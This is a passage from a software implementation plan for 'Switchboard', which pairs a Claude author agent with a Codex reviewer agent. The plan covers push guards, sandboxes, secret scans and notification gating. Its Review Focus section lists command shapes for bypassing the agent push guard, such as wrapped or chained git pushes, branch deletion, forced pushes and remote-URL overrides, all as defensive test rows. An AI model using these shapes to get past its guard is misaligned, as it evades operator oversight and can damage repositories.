# Switchboard Pair mode and attention gate Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (- [ ]) syntax for tracking.

**Goal:** Add **Pair**, a new workflow kind where a Claude author and a Codex reviewer talk through Core until both are satisfied, with one operator gate between planning and coding. Add **one attention gate** that decides what reaches the operator on the Inbox, Home and Telegram. Ship the Deliver noise fixes from the 2026-10-19 audit.

**Architecture:**
- Pair is a fourth `workflows.kind` (`pair`) on M4's engine, plugged in through `workflow/kinds.py` like `review_stack`.
- Its steps are `pair_plan`, `plan_gate`, `pair_code` and `published`. `PairChannel` runs the peer conversation: worker tools, delivery into the other session, rounds, verdicts, nudges, the round cap and escalation. It is called from `RunManager` through a `PairHandler` hook.
- `attention.py` is the pure rule (`decide(event, task, now)`). `attention_store.py` records each decision. Every Telegram send takes the recorded `Item`, so no notify path can skip the gate.

**Tech Stack:** Python 3.13 and uv, SQLite migrations, FastAPI, the Claude Agent SDK and the Codex app-server, pytest and the in-process E2E worlds in `switchboard/tests/e2e/`, React with Vite, Vitest and Playwright.

**Spec:** `docs/superpowers/specs/2026-10-19-pair-mode-and-attention-design.md`. Code locations for the noise fixes come from `docs/superpowers/research/reports/2026-10-19-switchboard-noise-audit.md`.

## Preflight rulings (2026-10-19)

The controller's preflight scan (25 findings) is adopted as proposed, except F9 (R2 stays). Each ruling is written into the task it changes; this list says where.

- **F1** (Tasks 1, 6, 7, 8): Task 1 adds the inert `RunSpec.pair_role`, `RunSpec.pair`, `RunSpec.scratch_dirs`, async `RuntimeCallbacks.pair_tool` and `pair_push_scan`, and `runtimes/pair_context.py` (`PairContext`). Tasks 6, 7 and 8 fill them in. `base.py` joins the fence list.
- **F2** (Tasks 1, 6, 7): Task 1 adds all `policy.decide` and `is_auto_allowed` keyword parameters with defaults. Tasks 6 and 7 add only fenced body branches.
- **F3** (Task 14): moves to W3 (waits on 2). Its tests read `attention_items` rows, not `w.interrupts()`, and do not assert `sent_at`.
- **F4** (Task 14): the build loop stops when **any** packet key repeats one from an earlier cycle (spec wins).
- **F5** (Tasks 14, 18): a crash is counted once per (task, step); with no `session_id` the first branch restarts instead of resuming. Task 18 calls `runs.failed(run, "crash", "never_started")`.
- **F6** (Tasks 2, 18): `UNREAD_KINDS` gains `pair.account_moved`, `pair.crash_resumed`, `pair.scan_note` (`account.moved` is renamed); Task 2 owns `test_every_emitted_kind_is_classified`; Task 18 adds `config_error` and `config_error.waiting`.
- **F7** (Task 2): seeded and not blocking is `Drop("seeded")` for every kind.
- **F8** (Task 2): `replaces = task.open_interrupt_key if task else None`, with a task-less test row.
- **F9** (Tasks 8, 15): not applied. R2 stays: the Codex reviewer has `workspaceWrite` on its own throwaway checkout only. Task 15 records `pair_reviewer`'s write leg as "throwaway checkout only".
- **F10** (Task 7): any `-c`/`--config-env` before `push` is denied; `can_use_tool` returns a result object and tests compare `.behavior`.
- **F11** (Tasks 2, 18): a config error is a blocking `failure` question the first time; a later delivery with the same open key raises no question and records `config_error.waiting` (Unread); Retry or close re-runs the waiting tasks.
- **F12** (Task 9): the nudge covers the author in `publish` and each agent owing a statement; `awaiting()` maps `statements`, `publish` and a capacity wait.
- **F13** (Task 9): `PairOut.agents[].state` and the five `stage` values.
- **F14** (Tasks 9, 12): `workflow/pair/admit.py` moves into Task 9; Task 12 keeps the sources.
- **F15** (Waves): W4 is 4, 10, 11, 18; W5 is 12, 13, 16; W6 is 17.
- **F16** (Tasks 3, 5): the stream `hello` frame, `Presence.drop` on close and `POST /api/focus` move to Task 3.
- **F17** (Waves): the fence list gains the missing shared files.
- **F18** (Tasks 5, 17): Task 5 owns the Moving rows; Task 17 no longer edits `home_api.py`.
- **F19** (Task 5): `event_of` calls `event_for_question` for question items.
- **F20** (Task 10): `isCrossRepository` is added to `PR_VIEW_FIELDS` and the gh allowlist.
- **F21** (Task 15): the `server_mode()` row asserts the doctor refusal, not `rule_of_two_check(...).ok`.
- **F22** (Tasks 1, 9): the expected text is "could not be loaded".
- **F23** (Task 18): `ERROR_WORDS["config_error"]`, and `render.py` is listed.
- **F24** (Tasks 4, 5): each absence-only test gains a positive control.
- **F25** (Tasks 3 to 18): docs and README entries are listed per task; Task 18 is in Sizes and Spec coverage.

## Global Constraints

- **Build base:** start after #73 and #74 merge. The chat's #74 tools (`sync_repo`, `github_read`, `watch_pr` in `USER_WAKE_TOOLS`) are assumed present.
- **Migration:** exactly one, **20** (main is at 19, `improve_findings`). It is owned by Task 1.
- **`pair.max_rounds`:** default **5** review rounds per phase, range 1 to 20. A Comment at the gate resets the limit **once**.
- **Peer messages:** at most **20 KB** each (`20 * 1024` UTF-8 bytes). A longer one is refused, never truncated. The whole conversation is kept on the task (`pair_messages`).
- **Branch:** `sb/<task-id>-<slug>`, made from the default branch. One worktree serves both phases.
- **`git push`** is allowed only to `origin`, with every destination `refs/heads/sb/<task-id>-*`. It is refused with `-f`, `--force`, `--force-with-lease`, a `+refspec`, `--mirror`, `--all`, `--tags` or `--delete`.
- **Before every push:** `exfil_scan.scan_candidate(base=merge-base(origin/<default>, HEAD), head=HEAD)`. A secret-class finding denies the push and names the file and line.
- **Laptop only:** `pair.enabled` defaults to true when `settings.worker_user` is unset and false when it is set. `pair.enabled: true` with `worker_user` is a config error.
- **Intake:** `pair.default_for_intake` defaults to true.
- **Telegram:**
  - at most **1 message per task per 30 s**, with bursts merged;
  - no message for a task the operator has open right now;
  - unknown presence always sends.
- **Crashes:** each agent is resumed once automatically, quietly. A **second crash of the same agent within 30 minutes** stops the task, which is an interrupt.
- **Stalls:** the first is a quiet restart; the second is an interrupt.
- **Silent turns:** a turn that ends with no tool call gets one nudge ("continue, or call verdict"). A second one escalates.
- **`done`:** the third failed verification stops the task.
- **Interrupt budget:** the Pair happy path sends exactly **3** interrupts: plan ready, PR ready, merged. Live check L-Pair allows at most **3** Telegram messages.
- **Reviewer:**
  - Codex (codex-a), with no network, no gh, no push and no MCP;
  - it never writes the author's worktree;
  - it may run the repo's `validation.commands` offline.
- **Author:**
  - Claude, on the account with the most headroom (`capacity.select_account`, least used, not cooling down);
  - it moves between Claude accounts on limits without asking.
- **Testing (AGENTS.md):**
  - E2E first, in the worlds in `switchboard/tests/e2e/`, with fakes only at external boundaries;
  - every scenario writes a deterministic `tests/e2e/artifacts/<name>.e2e.json`, compared with the committed file (`SWITCHBOARD_UPDATE_ARTIFACTS=1` rewrites it after an intended change);
  - an isolated test starts with a docstring listing how the unit can fail.
- **Commands:**
  - from `switchboard/`: `uv run pytest -q <path>` and `uv run ruff check .`;
  - from `switchboard/web-ui/`: `pnpm test`, `pnpm build` and `pnpm e2e:pair`.
- **Fences:** shared-file edits sit between `# Pair Task <n>` and `# end Pair Task <n>` (`// Pair Task <n>` in TypeScript).
- **Commits:** end with the implementing model's `Co-Authored-By` line.
- **Docs:**
  - each task adds its own fenced paragraph to `HOW-IT-WORKS.md` and lists it in its Files: new section **3a. Pair mode** (Tasks 1, 6 to 13, 15, 16) and new section **5b. The attention gate** (Tasks 2 to 5, 14, 17, 18);
  - each task that adds or changes a config key lists `switchboard/README.md` and adds the key there.

## Rulings (spec ambiguities resolved here; each with its cost if wrong)

| # | Question | Ruling | Cost if wrong |
|---|---|---|---|
| R1 | Two live runs on one task collide with the one-reservation-per-task index (`one_held_reservation_per_task`). | The reviewer runs on a **child task** (`parent_id` = the Pair task, title `Reviewer: <title>`), like a P2c helper. Its run carries the Pair step's `step_id`. | A hidden child row; UI lists filter children with a pair parent. |
| R2 | "Codex read-only sandbox over the worktree view" cannot run test suites that write caches. | The reviewer works in its **own detached checkout** of the author's committed HEAD (`<task>.review`), refreshed each round. Its Codex sandbox is `workspaceWrite` with `writableRoots` set to that checkout only, `networkAccess: false` and no git dir. The author's worktree is never writable for it. File-change requests are declined and never asked. Spec §4.2 and §4.4 "read-only / no write access" are read as no write to the work or anything shared (controller ruling, F9). Task 15 records `pair_reviewer`'s write leg as "throwaway checkout only". | One extra checkout per Pair task. If wrong: `readOnly` plus caches in TMPDIR (Task 8, S). |
| R3 | How Core learns the docs PR. | The planning phase also ends with `done(pr_url)`. Core verifies the draft PR the same way (exists, head is the task branch, head SHA = HEAD, draft), then raises the gate. | None; it is the same tool. |
| R4 | What the reviewer reviews. | `verdict(ready_for_review)` is refused while the worktree has uncommitted tracked changes. Core records `review_head_sha = HEAD`. | The author must commit before review. |
| R5 | What an escalation answer does to the round cap. | It sets `round_cap = round + max_rounds`, every time. A Comment at the gate resets it once, as the spec says. | More rounds after an operator answer. |
| R6 | A Deliver question that blocks a run but is not on the §6.2 Interrupt list (a permission card inside the worktree). | Every **blocking** question is an Interrupt. An Unread blocking question would stall a run with no signal. | Some in-worktree cards still reach the phone (fix 4 removes the scratch ones). |
| R7 | Focus suppression. | **Hold, never drop.** A held interrupt is pushed when focus ends (the stream closes or another task gets focus) while the item is still open. | One late push. |
| R8 | "Seeded never sent" against an interrupt decided live but unsent before a crash. | Seeded means rebuilt at startup and never decided before (`recover()` replays, inbox rebuilds). An `attention_items` interrupt with `sent_at IS NULL` from before the restart is sent **once** by `resend_undelivered`. | None. |
| R9 | An event kind the table does not know. | Interrupt with an immediate push (fail loud), plus a log line. A guard test pins every kind emitted in `src/`. | A noisy new kind until it is classified. |
| R10 | The Improve digest and the cache-TTL note are not in §6.2. | The digest is Unread (web notice only). The cache-TTL note is not recorded when the advice is "keep"; a change is an Interrupt (`advice.change`). | The digest is no longer on the phone. |
| R11 | The gate's "2-line summary". | Core takes the plan doc's first heading and its `**Goal:**` line, each cleaned by `steps.clean` (120 characters). | Wording depends on the doc's shape; a missing Goal line falls back to the title. |
| R12 | Who writes the escalation sentences. | Core's statement turn asks each agent for numbered lines `N. <point> — <position>`, sent with `send_to_peer` (captured, not forwarded). The open points are the reviewer's lines. Each "Author says" and "Reviewer says" is that side's line for N, cleaned and cut to 2 lines. Unmatched text goes behind Details. | Clumsy items when agents ignore the format. Details still has everything. |
| R13 | `published` as a step. | It has no runner: its state is `waiting` until the PR watcher reports merged (→ `succeeded`, `Finish("delivered")`, task `done`) or closed (→ `failed`, "Stopped" interrupt). | None. |
| R14 | Sessions across phases. | Each phase step starts fresh runs that **resume** the previous phase's sessions (`StepLaunch.resume_session` and `resume_account`, `handoff_prompt` on another account). | Longer context in coding. |
| R15 | Pushback on an approval. | Once per phase (`pushback_round`). A second one is refused: "call agree or verdict(escalate)". | One fewer pushback. |
| R16 | Chat replies and the chat relay. | A reply to the operator's own message (`chat.reply`) always sends. Orchestrator text from any other wake (`chat.relay`) is Unread: it appears in the web chat only, because Telegram already carries the gate or escalation item itself. | The phone no longer gets relay prose. |
| R17 | An implicit push destination. | Bare `git push`, `git push origin` and a `HEAD` source without `:<dst>` are denied, with a hint to name `HEAD:refs/heads/sb/<task-id>-<slug>`. | One extra retry by the agent. |
| R18 | Global run slots: a Pair task needs two runs. | The reviewer child's run is a lent slot (P2c H6 rule): a Pair task takes one `max_concurrent_runs` slot. Account `max_runs` still applies. | Two Pair tasks can run four sessions on a laptop. |
| R19 | The author's Linear access. | `linear_read(ref)` and `linear_comment(ref, text)` run in Core (the Linear key never enters the sandbox). A comment goes through `LinearOutbox` as a `comment` op. | None. |
| R20 | `pr.merged` arrives after the task closes on merge. | `pr.merged` and the task's own final outcome are exempt from "Drop for closed tasks". | None. |
| R21 | §3.2 lists only `approve`/`changes` for the reviewer, but D4 says "either agent may also escalate". | The reviewer's verdicts are `approve`, `changes` and `escalate`. | One more reviewer verdict kind. |

## Review Focus

These five failure modes would bite the operator, and no task's ordinary tests would catch them. Each one has a test in the task that owns the code.

1. **A blocking item never reaches the operator.** Examples: a gate raised while the dashboard has the task open, then the tab is closed; a seeded flag on a live gate; an Unread decision on a question that blocks a run. The run waits forever with no push.
   - *Test:* Task 3 `test_focus_holds_then_pushes_when_the_stream_closes` and Task 2 `test_blocking_events_are_never_unread_or_dropped`.
2. **The push guard is bypassed by command shape.** Examples: `cd x && git push origin main`, `git -C . push`, `env git push`, `sh -c "git push …"`, `git push origin sb/t_x-a:main`, `git push origin :sb/t_x-a`, `git push https://github.com/o/r sb/t_x-a`, `git push --force-with-lease`, `git -c remote.origin.url=… push`, and `gh api -X DELETE` written as `gh api --method=delete`.
   - *Test:* Task 7 `test_push_guard_hostile_table`, where every row must deny.
3. **The conversation livelocks.** Examples: both sessions idle and nobody's move; a peer message recorded but lost in a restart before delivery; a reviewer stuck in a capacity wait while the author idles.
   - *Test:* Task 11 `test_restart_between_record_and_delivery_delivers_once`. Task 9 `test_every_idle_leaves_someone_to_move` asserts after every scripted turn that `awaiting` names an agent with a live run, an operator question, or a capacity wait.
4. **`done` accepts the wrong PR, or approval survives a plan change.** Examples: a PR whose head owner is a fork; a second PR on the same branch; a plan file renamed after approval.
   - *Test:* Task 10 `test_done_refuses_fork_and_second_pr` and `test_plan_rename_after_approval_reopens_the_gate`.
5. **The `pair_author` accepted risk hides a real violation.** Examples: a builder that gained all three legs, a `pair_reviewer` with network, or Pair on a server, all reading PASS.
   - *Test:* Task 15 `test_accepted_risk_is_scoped_to_pair_author_on_a_laptop` (mutation rows: builder plus WebFetch, reviewer with `networkAccess: true`, `worker_user` set).

## File Structure

| File | Responsibility | Task |
|---|---|---|
| `switchboard/src/switchboard/core/migrations.py` | migration 20 | 1 |
| `switchboard/src/switchboard/config.py` | `PairSettings`, `Settings.pair`, `pair_enabled()`, server refusal; `notify_first_stall` default; `heartbeat.session_start_seconds` | 1, 4, 18 |
| `switchboard/src/switchboard/core/models.py` | `WORKFLOW_KINDS += "pair"` | 1 |
| `switchboard/src/switchboard/workflow/records.py` | step kinds `pair_plan`, `pair_code`, `published` | 1 |
| `switchboard/src/switchboard/workflow/transitions.py` | `FIRST_STEPS += "pair_plan"` | 1 |
| `switchboard/src/switchboard/workflow/kinds.py` | `KINDS["pair"]`, `KIND_STEPS`, `FAILURE_ACTIONS`, `PERSONA_SLOTS`, `STEP_LABELS` | 1 |
| `switchboard/src/switchboard/workflow/pair/records.py` (new) | `pair_state` and `pair_messages` reads and writes | 1 |
| `switchboard/src/switchboard/attention.py` (new) | pure `decide`, kinds table (`config_error` kinds added by Task 18) | 2, 18 |
| `switchboard/src/switchboard/attention_store.py` (new) | items, facts, acknowledge, presence, seeded, `event_for_question` | 2, 3 |
| `switchboard/src/switchboard/channels/telegram.py` | one gated `post`, burst merge, focus hold, silent | 3 |
| `switchboard/src/switchboard/channels/telegram_api.py` | `disable_notification` | 3 |
| `switchboard/src/switchboard/app.py` | gate wiring, presence, `PairChannel` binding | 3, 4, 9 |
| `switchboard/src/switchboard/prwatch/notices.py` | notices recorded with an attention item | 3 |
| `switchboard/src/switchboard/orchestrator/agent.py` | relay gating; no echo wake (fix 8) | 4 |
| `switchboard/src/switchboard/core/stalls.py` | first stall Unread (fix 9) | 4 |
| `switchboard/src/switchboard/improve/proposals.py` | digest counts new-since-last (fix 10); Improve starts as Pair | 4, 12 |
| `switchboard/src/switchboard/jobs/cache_ttl_job.py` | note only on change (fix 11) | 4 |
| `switchboard/src/switchboard/channels/render.py` | routine wording (fix 7), error words, Pair texts, stuck text, `config_error` word | 4, 10, 14, 18 |
| `switchboard/src/switchboard/orchestrator/prompt.py` | answer product questions (fix 7); Pair tools | 4, 13 |
| `switchboard/src/switchboard/inbox.py` | items through `attention.decide`, one per task, drops (fixes 5, 6) | 5 |
| `switchboard/src/switchboard/web/home_api.py` | Needs you (interrupts only), Moving (phase, round, age), unread flags | 5 |
| `switchboard/src/switchboard/web/workflow_api.py` | `delivered()` drops merged and closed (fix 5) | 5 |
| `switchboard/src/switchboard/web/attention_api.py` (new) | `POST /api/focus` (Task 3 creates it), `POST /api/tasks/{id}/ack` (Task 5) | 3, 5 |
| `switchboard/src/switchboard/web/stream.py` | `hello` event with `stream_id`; presence drop on close | 3 |
| `switchboard/src/switchboard/runtimes/worker_tools.py` | `send_to_peer`, `verdict`, `done`, `linear_read`, `linear_comment` | 6 |
| `switchboard/src/switchboard/runtimes/base.py` | inert `RunSpec.pair_role`, `RunSpec.pair`, `RunSpec.scratch_dirs`, `RuntimeCallbacks.pair_tool`, `pair_push_scan` (Task 1); filled in by 6, 7 | 1, 6, 7 |
| `switchboard/src/switchboard/runtimes/pair_context.py` (new) | `PairContext` | 1 |
| `switchboard/src/switchboard/runtimes/claude.py` | worker server and Pair tools; guard and scan; author credentials and egress | 6, 7, 8 |
| `switchboard/src/switchboard/runtimes/codex.py` | Pair dynamic tools; reviewer sandbox and declines | 6, 8 |
| `switchboard/src/switchboard/runtimes/fake.py` | `call_pair_tool` | 6 |
| `switchboard/src/switchboard/core/runs.py` | `PairHandler` hook, `pair_tool`, scan callback, crash and recover fixes, Pair failures and limits | 6, 7, 9, 11, 14 |
| `switchboard/src/switchboard/workflow/pair/linear_tools.py` (new) | Core-run Linear read and comment | 6 |
| `switchboard/src/switchboard/runtimes/pair_guard.py` (new) | pure push and gh guard | 7 |
| `switchboard/src/switchboard/runtimes/approval_kind.py` | public `split_commands` | 7 |
| `switchboard/src/switchboard/runtimes/policy.py` | inert `decide`/`is_auto_allowed` parameters (Task 1); Pair author rules; scratch auto-allow (fix 4); Pair tool ids | 1, 6, 7 |
| `switchboard/src/switchboard/core/workspace_env.py` | `scratch_dirs()` | 7 |
| `switchboard/src/switchboard/runtimes/tool_profiles.py` | `PAIR_AUTHOR_TOOLS`, `PAIR_REVIEWER_TOOLS` | 8 |
| `switchboard/src/switchboard/personas_seed.yaml` | `pair-author`, `pair-reviewer` | 8 |
| `switchboard/src/switchboard/core/persona_resolve.py` | `PAIR_SEED_KEYS`, `pair_personas()` | 8 |
| `switchboard/src/switchboard/runtimes/egress.py` | author hosts | 8 |
| `switchboard/src/switchboard/workflow/pair/kind.py` (new) | `PairKind`: decide, gate, answers, finish, recover | 9, 10, 11 |
| `switchboard/src/switchboard/workflow/pair/steps.py` (new) | worktree, author run, reviewer child and checkout | 9 |
| `switchboard/src/switchboard/workflow/pair/channel.py` (new) | `PairChannel`: tools, delivery, rounds, nudges, cap, escalation | 9 |
| `switchboard/src/switchboard/workflow/pair/prompts.py` (new) | phase briefs | 9, 10 |
| `switchboard/src/switchboard/workflow/engine.py` | `answer_tx` kind hook, `keep_step` plan entry, Pair stall route, Pair intake write-back | 9, 11, 12 |
| `switchboard/src/switchboard/web/pair_api.py` (new) | `GET /api/pair/{task_id}`, `POST /api/pair/{task_id}/messages` | 9 |
| `switchboard/src/switchboard/workflow/pair/publish.py` (new) | `done` verification, receipt, watch hand-off, merge and close | 10 |
| `switchboard/src/switchboard/prwatch/poller.py` | Pair merged and closed hook | 10 |
| `switchboard/src/switchboard/prwatch/gh_reads.py` | `isCrossRepository` in `PR_VIEW_FIELDS` and the gh allowlist | 10 |
| `switchboard/src/switchboard/workflow/pair/recovery.py` (new) | limits, waits, crashes, stalls, restart | 11 |
| `switchboard/src/switchboard/core/capacity.py` | Pair reviewer lent slot | 11 |
| `switchboard/src/switchboard/workflow/pair/admit.py` (new) | `admit_pair`, `start_pair` | 9 |
| `switchboard/src/switchboard/web/api.py`, `web/models.py` | `POST /tasks` with `workflow` and `max_rounds` | 12 |
| `switchboard/src/switchboard/linear/intake.py`, `github_issues/intake.py` | `default_for_intake` | 12 |
| `switchboard/src/switchboard/improve/miner.py`, `improve/store.py` | pattern-key merge (fix 2) | 12 |
| `switchboard/src/switchboard/orchestrator/tools.py`, `orchestrator/policy.py` | chat tools and their classes | 13 |
| `switchboard/src/switchboard/workflow/blockers.py` (new) | blocker keys | 14 |
| `switchboard/src/switchboard/workflow/core_steps.py`, `workflow/agent_steps.py`, `workflow/questions.py` | repeat stop, `one_more_cycle` rule; config errors (core_steps) | 14, 18 |
| `switchboard/src/switchboard/security/rule_of_two.py`, `security/probe.py` | Pair roles, accepted risk, new tool labels | 6, 13, 15 |
| `switchboard/src/switchboard/doctor.py` | Pair checks; `validation config` line | 15, 18 |
| `switchboard/web-ui/src/pages/NewTask.tsx`, `components/NewTaskSheet.tsx` | Pair / Deliver switch, Max rounds | 16 |
| `switchboard/web-ui/src/pages/PairTaskPage.tsx` (new), `components/PairStages.tsx` (new), `components/PairConversation.tsx` (new) | Pair task page | 16 |
| `switchboard/web-ui/src/App.tsx`, `api/queries.ts`, `api/schema.d.ts` | route, queries, generated types | 16, 17 |
| `switchboard/web-ui/src/pages/Home.tsx`, `components/InboxList.tsx`, `components/RowMenu.tsx`, `live/LiveEvents.tsx`, `lib/focus.ts` (new) | one-button cards, `⋯`, unread dot, focus | 17 |
| `switchboard/tests/e2e/pair_harness.py` (new) | `PairGuardWorld` (Task 7 creates it), then `PairWorld` and `PairAgents` | 7, 9 |
| `switchboard/tests/e2e/pair_server.py` (new), `web-ui/e2e/pair.spec.ts` (new), `web-ui/playwright.pair.config.ts` (new) | browser world | 16, 17 |

## Waves (AGENTS.md parallel execution)

| Wave | Tasks (each in its own worktree) | Waits on |
|---|---|---|
| W1 | 1 | none |
| W2 | 2, 6, 7, 8 | 1 (Tasks 6, 7 and 8 fill in the inert fields Task 1 adds) |
| W3 | 3, 5, 9, 14, 15 | 3 and 5 need 2; 9 needs 6, 7 and 8 (7 creates `pair_harness.py`); 14 needs 2; 15 needs 7 and 8 |
| W4 | 4, 10, 11, 18 | 4 needs 3; 10 needs 3 and 9; 11 needs 9; 18 needs 2 and 14 |
| W5 | 12, 13, 16 | 12 needs 9 and 10; 13 needs 9 and 10; 16 needs 9 and 10, and the `TaskCreate` fields of 12 (merge 12 first, then `pnpm gen:api`) |
| W6 | 17, 19 | 17: 5 and 16 (and 3 for the stream and focus API); 19: 13 (and 11 for account moves, 10 for rounds) |

The controller runs the full suite once per wave. Then it runs live check L-Pair (spec §9) after merge and records the result in `docs/superpowers/followups/README.md`.

Shared files that need fences:
- `core/runs.py`: Tasks 4, 6, 7, 9, 11, 14
- `workflow/engine.py`: Tasks 4, 9, 11, 12
- `channels/render.py`: Tasks 4, 10, 14, 18
- `app.py`: Tasks 3, 4, 9
- `config.py`: Tasks 1, 4, 18
- `runtimes/base.py`: Tasks 1, 6, 7
- `runtimes/policy.py`: Tasks 1, 6, 7
- `runtimes/claude.py`: Tasks 6, 7, 8
- `runtimes/codex.py`: Tasks 6, 8
- `security/rule_of_two.py`: Tasks 6, 13, 15
- `security/probe.py`: Tasks 13, 15
- `improve/proposals.py`: Tasks 4, 12
- `orchestrator/prompt.py`: Tasks 4, 13
- `workflow/core_steps.py`: Tasks 14, 18
- `doctor.py`: Tasks 15, 18
- `attention_store.py`: Tasks 2, 3
- `attention.py`: Tasks 2, 18
- `workflow/pair/kind.py`, `workflow/pair/channel.py`, `workflow/pair/prompts.py`: Tasks 9, 10, 11 (10 and 11 run in parallel in W4)
- `web/attention_api.py`: Tasks 3, 5
- `tests/e2e/pair_harness.py`: Tasks 7, 9
- `web-ui/src/api/queries.ts`: Tasks 16, 17
- `HOW-IT-WORKS.md` and `switchboard/README.md`: every task

Sizes: T1 S, T2 M, T3 M, T4 M, T5 M, T6 M, T7 M, T8 M, T9 L, T10 L, T11 M, T12 M, T13 M, T14 M, T15 M, T16 M, T17 M, T18 M.

---

### Task 1: Foundation: migration 20, `pair` settings, kind registration, Pair records

**Files:**
- Modify:
  - `switchboard/src/switchboard/core/migrations.py`
  - `switchboard/src/switchboard/config.py`
  - `switchboard/src/switchboard/core/models.py`
  - `switchboard/src/switchboard/workflow/records.py`
  - `switchboard/src/switchboard/workflow/transitions.py`
  - `switchboard/src/switchboard/workflow/kinds.py`
  - `switchboard/src/switchboard/runtimes/base.py` (inert fields; fence `# Pair Task 1`)
  - `switchboard/src/switchboard/runtimes/policy.py` (inert parameters only)
  - `HOW-IT-WORKS.md` (new §3a stub)
  - `switchboard/README.md` (`pair:` keys)
- Create:
  - `switchboard/src/switchboard/workflow/pair/__init__.py`
  - `switchboard/src/switchboard/workflow/pair/records.py`
  - `switchboard/src/switchboard/runtimes/pair_context.py`
- Test:
  - `switchboard/tests/test_migration_20.py`
  - `switchboard/tests/e2e/test_pair_config.py`
  - artifact `switchboard/tests/e2e/artifacts/pair_config.e2e.json`

**Interfaces:**
- **Produces, migration 20.** Additive only.

  | Change | Columns or rule |
  |---|---|
  | `ALTER TABLE tasks ADD COLUMN acknowledged_at TEXT` | |
  | `pair_state` | `workflow_id` PK → `workflows`; `phase` CHECK `plan`/`code`; `round` INT 0; `round_cap` INT; `comment_reset_used` INT 0; `awaiting` CHECK `author`/`reviewer`/`operator`/`statements`/`publish`; `approved_round` INT; `pushback_round` INT; `nudges_json` `'{}'`; `statements_json` `'{}'`; `author_run_id`, `reviewer_run_id`, `reviewer_task_id`, `review_head_sha`, `approved_sha`, `approved_at`, `pr_number` INT, `pr_url`; `done_failures` INT 0; `updated_at` |
  | `pair_messages` | `id` PK; `workflow_id`; `seq` (UNIQUE with `workflow_id`); `phase`; `round`; `sender` CHECK `author`/`reviewer`/`operator`/`core`; `recipient` CHECK `author`/`reviewer`/`both`/`operator`/`none`; `kind` CHECK `message`/`verdict`/`nudge`/`statement`/`operator`/`escalation`/`done`/`core`; `verdict` CHECK `approve`/`changes`/`ready_for_review`/`agree`/`escalate` or NULL; `text`; `delivered_at`; `created_at` |
  | `attention_items` | `id` PK; `task_id`; `event_kind`; `key` UNIQUE; `decision` CHECK `interrupt`/`unread`/`drop`; `blocking` INT; `seeded` INT; `silent` INT; `message_id`; `sent_at`; `replaced_by`; `closed_at`; `created_at` |
  | `UNIQUE INDEX one_open_interrupt_per_task` | on `attention_items(task_id)` WHERE `decision='interrupt' AND closed_at IS NULL AND task_id IS NOT NULL` |
  | `INDEX attention_items_message` | on `attention_items(message_id)` |
  | `blocker_keys` | `workflow_id`, `key` (PK together); `packet_ref`; `sentence`; `first_cycle`; `last_cycle`; `seen` INT 1 |

- **Produces, `config.py`:**
  ```python
  class PairSettings(BaseModel):
      enabled: bool | None = None          # None: true on a laptop, false on a server
      default_for_intake: bool = True
      max_rounds: int = Field(default=5, ge=1, le=20)
  Settings.pair: PairSettings
  def pair_enabled(settings: Settings) -> bool
  # Config validator `_pair_not_on_server`: worker_user set and pair.enabled is True -> ValueError
  #   "pair.enabled: true is refused in server mode until per-task scoped tokens exist"
  ```
- **Produces, registration:**
  - `core.models.WORKFLOW_KINDS += ("pair",)`;
  - `records.STEP_KINDS += ("pair_plan", "pair_code", "published")` and `records.AGENT_KINDS += ("pair_plan", "pair_code")`;
  - `transitions.FIRST_STEPS += ("pair_plan",)`;
  - `kinds.KINDS["pair"] = "switchboard.workflow.pair.kind:PairKind"`, `KIND_STEPS["pair"] = ("pair_plan", "pair_code", "published")`, `FAILURE_ACTIONS["pair"] = ("retry_step", "cancel", "extend_budget")`, `PERSONA_SLOTS |= {"pair_plan": "author", "pair_code": "author"}`, `STEP_LABELS |= {"pair_plan": "Planning", "pair_code": "Coding", "published": "PR"}`;
  - `plan_gate` stays M4's step kind, and `PairKind.decide` raises it itself.
- **Produces, `workflow/pair/records.py`:**
  ```python
  PEER_MESSAGE_MAX_BYTES = 20 * 1024
  Phase = Literal["plan", "code"]; Role = Literal["author", "reviewer"]
  @dataclass(frozen=True) class PairState: ...   # one field per pair_state column; nudges: dict[str, int]; statements: dict[str, str]
  @dataclass(frozen=True) class PairMessage: ...  # one field per pair_messages column
  def create_state_tx(core: Core, wf_id: str, *, round_cap: int) -> PairState
  def get_state(core: Core, wf_id: str) -> PairState
  def update_state_tx(core: Core, wf_id: str, **cols: Any) -> PairState
  def append_message_tx(core: Core, wf_id: str, *, sender: str, recipient: str, kind: str,
                        text: str, verdict: str | None = None) -> PairMessage   # ValueError over 20 KB
  def undelivered(core: Core, wf_id: str, recipient: Role) -> list[PairMessage]
  def mark_delivered_tx(core: Core, message_id: str) -> None
  def conversation(core: Core, wf_id: str, *, phase: Phase | None = None) -> list[PairMessage]
  def state_for_run(core: Core, run_id: str) -> PairState | None
  ```
- **Produces, inert hooks (F1, F2).** Tasks 6, 7 and 8 run in parallel in W2 and share these signatures, so Task 1 adds them all with defaults and no behaviour. Tasks 6, 7 and 8 only fill them in:
  ```python
  # runtimes/pair_context.py (the one home of PairContext; Task 7 imports it)
  @dataclass(frozen=True) class PairContext:
      task_id: str; repo_slug: str; default_branch: str; pr_number: int | None
      cwd: Path; scratch: tuple[Path, ...]
  # runtimes/base.py
  RunSpec.pair_role: Literal["author", "reviewer"] | None = None
  RunSpec.pair: PairContext | None = None
  RunSpec.scratch_dirs: tuple[Path, ...] = ()
  async RuntimeCallbacks.pair_tool(run_id: str, name: str, body: dict[str, Any]) -> str   # default: raise NotImplementedError
  async RuntimeCallbacks.pair_push_scan(run_id: str) -> str | None                         # default: raise NotImplementedError
  # runtimes/policy.py
  decide(..., pair_tools: frozenset[str] = frozenset(), pair: PairContext | None = None,
         scratch: tuple[Path, ...] = ())            # no behaviour yet
  is_auto_allowed(..., *, scratch: tuple[Path, ...] = ())   # no behaviour yet
  ```
  Every `RuntimeCallbacks` method is `async`, so `pair_tool` and `pair_push_scan` are too.

  A `pair` workflow whose module `kind.py` is missing waits with `KindNotBuilt` ("workflow kind 'pair' could not be loaded") until Task 9 adds `kind.py`.

- [ ] **Step 1: Write the failing tests.**
  ```python
  # tests/test_migration_20.py  (failure modes: not additive, an index missing, a 19 DB not upgradable)
  def test_migration_20_from_19_adds_pair_and_attention_tables(tmp_path):
      conn = db_at_version(tmp_path, 19); migrate(conn)
      assert schema_version(conn) == 20
      assert {"pair_state", "pair_messages", "attention_items", "blocker_keys"} <= tables(conn)
      assert "acknowledged_at" in columns(conn, "tasks")
  def test_one_open_interrupt_per_task(tmp_path):
      insert_item(conn, task="t1", decision="interrupt")
